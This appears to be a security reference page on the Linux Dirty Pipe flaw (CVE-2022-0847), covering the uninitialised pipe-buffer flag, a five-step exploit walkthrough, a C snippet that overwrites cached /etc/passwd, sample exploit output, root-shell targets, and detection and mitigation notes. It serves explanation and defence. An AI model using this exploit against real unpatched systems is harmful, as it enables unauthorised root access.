# Dirty Pipe pipe page-cache write (CVE-2022-0847)

> A stale, uninitialized `PIPE_BUF_FLAG_CAN_MERGE` flag on a splice-loaded pipe buffer lets an unprivileged process merge data straight into the page cache of a read-only file.

## Mechanism

Dirty Pipe is an uninitialized-`flags` bug in `struct pipe_buffer`. Commit `241699cd72a8` ("new iov_iter flavour: pipe-backed", Linux 4.9, 2016) introduced pipe-buffer allocation paths that never initialize the buffer's `flags` member. This was harmless until Linux 5.8's commit `f6dd975583bd` ("pipe: merge anon_pipe_buf*_ops") gave a meaning to the per-buffer flag `PIPE_BUF_FLAG_CAN_MERGE`: it tells the pipe write path that a following `write()` may *append into the existing buffer's backing page* instead of allocating a fresh anonymous page.

!!! note
    The invariant is: **only a pipe-owned anonymous page may be merged into; a page-cache page referenced via `splice()` must never be writable through the pipe.** Anonymous pipe writes use `anon_pipe_buf_ops` (mergeable, the pipe owns the page). File data pulled in by `splice()` uses `page_cache_pipe_buf_ops` and points at a real **page-cache page**. The bug: when `copy_page_to_iter_pipe()` (and `push_pipe()`) load file data into a `pipe_buffer`, they leave `flags` uninitialized, so a stale `PIPE_BUF_FLAG_CAN_MERGE` left over from a previously-used anonymous buffer remains set on the page-cache-backed buffer. The next `write()` to the pipe then *merges* the attacker's bytes directly into the file's page cache. Writing to a pipe performs **no file-permission check**, and the page cache is kernel-writable, so this overwrites read-only files, immutable files, files on read-only mounts, and read-only snapshots.

!!! warning
    Limitations: the attacker still needs **read** access to the target file; the write **cannot start on a page boundary** (you splice the byte just before your target offset to set up the mergeable buffer); the write **cannot cross a page boundary**; and the file **cannot be resized** (the change is in cache, not appended on disk).

## Walkthrough

Max Kellermann's PoC is five steps:

```
1. Create a pipe.
2. Fill the pipe completely with arbitrary bytes, so every
   struct pipe_buffer on the ring has PIPE_BUF_FLAG_CAN_MERGE set.
3. Drain the pipe (read all the data back out). The buffers are
   now empty but the stale CAN_MERGE flag remains.
4. splice() one byte from the read-only target file into the pipe,
   at the offset immediately before the bytes you want to overwrite:
        splice(fd_target, &offset, pipe_w, NULL, 1, 0);
   copy_page_to_iter_pipe() never clears flags, so the spliced
   page-cache buffer keeps the stale CAN_MERGE flag.
5. write(pipe_w, payload, len);
   Instead of allocating a new buffer, the write merges payload
   into the page-cache page of the read-only target file.
```

The target is opened `O_RDONLY` and no write permission is required:

```c
int fd = open("/etc/passwd", O_RDONLY);  // read-only is enough
// prepare_pipe(): fill then drain to set+leave CAN_MERGE
prepare_pipe(p);
loff_t off = offset - 1;
ssize_t n = splice(fd, &off, p[1], NULL, 1, 0);   // load 1 byte
write(p[1], data, data_size);                     // merge into cache
```

??? example "Expected result"
    ```
    $ ./dirtypipe /etc/passwd 4 'AAAAAAAA...'
    Splicing 1 byte from offset 3 into the pipe...
    Writing 8 bytes to the pipe...
    It worked!
    ```
    The bytes of the read-only file's cached contents are now attacker-controlled. Classic targets: inject a known password hash into `/etc/passwd`, or overwrite cached bytes of a root-owned setuid binary (hijacking it transiently) to gain a root shell.

## Detection

- `splice()` of tiny lengths from read-only files immediately followed by `write()` into the same pipe is anomalous; trace `splice`/`write` pairs on pipes.
- Watch for unexpected mutation of cached read-only system files (`/etc/passwd`, package-owned binaries) without a corresponding on-disk change.

## Mitigation

Fixed in Linux 5.16.11, 5.15.25, and 5.10.102 by initializing the `flags` member in `copy_page_to_iter_pipe()` and `push_pipe()`. Affected: 5.8 through those fixes (and stable backports 5.15.0-5.15.24, 5.10.0-5.10.101, 5.16.0-5.16.10).

## References

- [The Dirty Pipe Vulnerability (Max Kellermann)](https://dirtypipe.cm4all.com/)
